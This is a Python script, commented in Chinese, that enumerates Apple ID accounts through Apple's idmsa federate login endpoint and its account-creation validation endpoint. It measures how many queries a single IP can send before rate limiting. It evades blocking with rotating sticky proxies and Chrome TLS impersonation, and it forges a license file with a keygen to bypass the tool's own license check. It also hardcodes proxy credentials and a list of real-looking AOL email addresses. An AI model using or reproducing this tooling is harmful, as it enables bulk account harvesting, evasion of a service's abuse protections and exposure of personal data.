#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
找"能复用"的接口 · 测登录链路 idmsa federate(账号存在性查询):
  (1) 单个IP 连打多枪 → per-IP 复用度(能打几枪不被 503/429)?
  (2) 响应/头是否区分【已注册 vs 未注册】(对照引擎 create 端点 GT)?
若 高复用 + 能判注册 → 就是回高速的路; 若 也墙/不区分 → 确认无可复用接口。
"""
import os
import sys
import shutil
import uuid

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

from curl_cffi import requests as rq

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36")
FEDERATE = "https://idmsa.apple.com/appleauth/auth/federate"
# 候选 serviceKey(widget-key): 用户抓的 + 业界常见 Apple ID 管理 serviceKey
SVC_KEYS = [
    "d39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d",
    "af1139274f266b22b68c2a3e7ad932cb3c0bbe854e13a79af78dcc73136882c3",
]
EMAILS = ["1227647226@aol.com", "18082951108@aol.com", "187pascal.nice@aol.com",
          "2018simona@aol.com", "314644@aol.com", "358563@aol.com",
          "511823@aol.com", "99giotan@aol.com"]


def sticky_proxy(tag):
    import check_appleid_create as eng
    base = eng.parse_proxy('us.urp.bestgo.work:12000:USER242214-zone-custom:a52630')
    return eng._apply_sticky_proxy(base, tag)


def ground_truth(emails):
    gt = {}
    lic = os.path.join(HERE, 'license.key'); bak = lic + '.bak_fed'
    try:
        import license_guard, keygen
        mc = license_guard.machine_code()
        if os.path.exists(lic):
            shutil.copy2(lic, bak)
        with open(lic, 'w', encoding='utf-8') as f:
            f.write(keygen.make_license(mc))
        import check_appleid_create as eng
        eng._ensure_secrets(HERE)
        proxy = eng.parse_proxy('us.urp.bestgo.work:12000:USER242214-zone-custom:a52630')
        CREATE = 'https://account.apple.com/account/create/validation/appleid'
        for em in emails:
            try:
                ap = eng.AppleIDSession(proxy, max_uses=100000)
                ok, _ = eng.init_session(ap)
                if not ok:
                    gt[em] = '?'; ap.reset(); continue
                hh = {**eng.build_browser_headers(), 'Accept': 'application/json',
                      'Content-Type': 'application/json', 'Origin': 'https://account.apple.com',
                      'Referer': 'https://account.apple.com/account'}
                if ap.session_id: hh['X-Apple-ID-Session-Id'] = ap.session_id
                if ap.scnt: hh['scnt'] = ap.scnt
                if ap.hc_solution: hh['X-Apple-HC'] = ap.hc_solution
                pl = {"account": {"name": em, "person": {"name": {"firstName": "Test",
                      "lastName": "User"}, "birthday": "1990-01-15"}}}
                r = ap.session.post(CREATE, headers=hh, json=pl, proxies=ap.proxies(),
                                    timeout=15, allow_redirects=False)
                gt[em] = 'REG' if 'alreadyused' in (r.text or '').lower() else (
                    'UNREG' if r.status_code == 400 else f'{r.status_code}')
                ap.reset()
            except Exception:
                gt[em] = '?'
    except Exception as e:
        print(f"  (GT 不可用: {type(e).__name__})")
    finally:
        try:
            if os.path.exists(bak):
                shutil.copy2(bak, lic); os.remove(bak)
        except Exception:
            pass
    return gt


def fed_headers(svc):
    return {"user-agent": UA,
            "accept": "application/json, text/javascript, */*; q=0.01",
            "content-type": "application/json",
            "accept-language": "en-US,en;q=0.9",
            "origin": "https://idmsa.apple.com",
            "referer": "https://idmsa.apple.com/",
            "x-apple-widget-key": svc, "x-apple-oauth-client-id": svc,
            "x-requested-with": "XMLHttpRequest",
            "x-apple-domain-id": "1"}


def main():
    print("找可复用接口: idmsa federate 账号存在性查询")
    print("=" * 90)
    print("GT (引擎 create):")
    gt = ground_truth(EMAILS)
    print(f"  {gt}")

    # 先探哪个 serviceKey 可用(单枪)
    good_svc = None
    for svc in SVC_KEYS:
        tag = "fd" + uuid.uuid4().hex[:6]
        pxy = sticky_proxy(tag)
        s = rq.Session(); s.proxies = {"http": pxy, "https": pxy}
        try:
            r = s.post(FEDERATE + "?isRememberMeEnabled=true", headers=fed_headers(svc),
                       json={"accountName": EMAILS[0], "rememberMe": True},
                       timeout=15, impersonate="chrome", allow_redirects=False)
            print(f"\nserviceKey {svc[:12]}.. → [{r.status_code}] body={(r.text or '')[:160]}")
            if r.status_code in (200, 409, 302):
                good_svc = svc
                s.close(); break
        except Exception as e:
            print(f"\nserviceKey {svc[:12]}.. → EXC {type(e).__name__}")
        s.close()

    if not good_svc:
        print("\n两个 serviceKey 都不通(federate 需正确 widget-key/OAuth 上下文)。")
        return

    # 复用度 + 信号: 单IP 连打各号
    print(f"\n[复用测试] serviceKey {good_svc[:12]}.. 单个IP连打:")
    tag = "fx" + uuid.uuid4().hex[:6]
    pxy = sticky_proxy(tag)
    s = rq.Session(); s.proxies = {"http": pxy, "https": pxy}
    ok_n = 0; blocked = False
    for em in EMAILS:
        try:
            r = s.post(FEDERATE + "?isRememberMeEnabled=true", headers=fed_headers(good_svc),
                       json={"accountName": em, "rememberMe": True},
                       timeout=15, impersonate="chrome", allow_redirects=False)
            sid = r.headers.get("x-apple-id-session-id", "")
            body = (r.text or "").replace("\n", " ")[:150]
            print(f"  {em:26} GT={gt.get(em,'?'):5} [{r.status_code}] sid={'有' if sid else ''} {body}")
            if r.status_code == 200 and not blocked:
                ok_n += 1
            if r.status_code in (503, 429):
                blocked = True
        except Exception as e:
            print(f"  {em:26} EXC {type(e).__name__}")
    print(f"    → 单IP 阻断前成功 {ok_n} 枪")
    s.close()


if __name__ == "__main__":
    main()
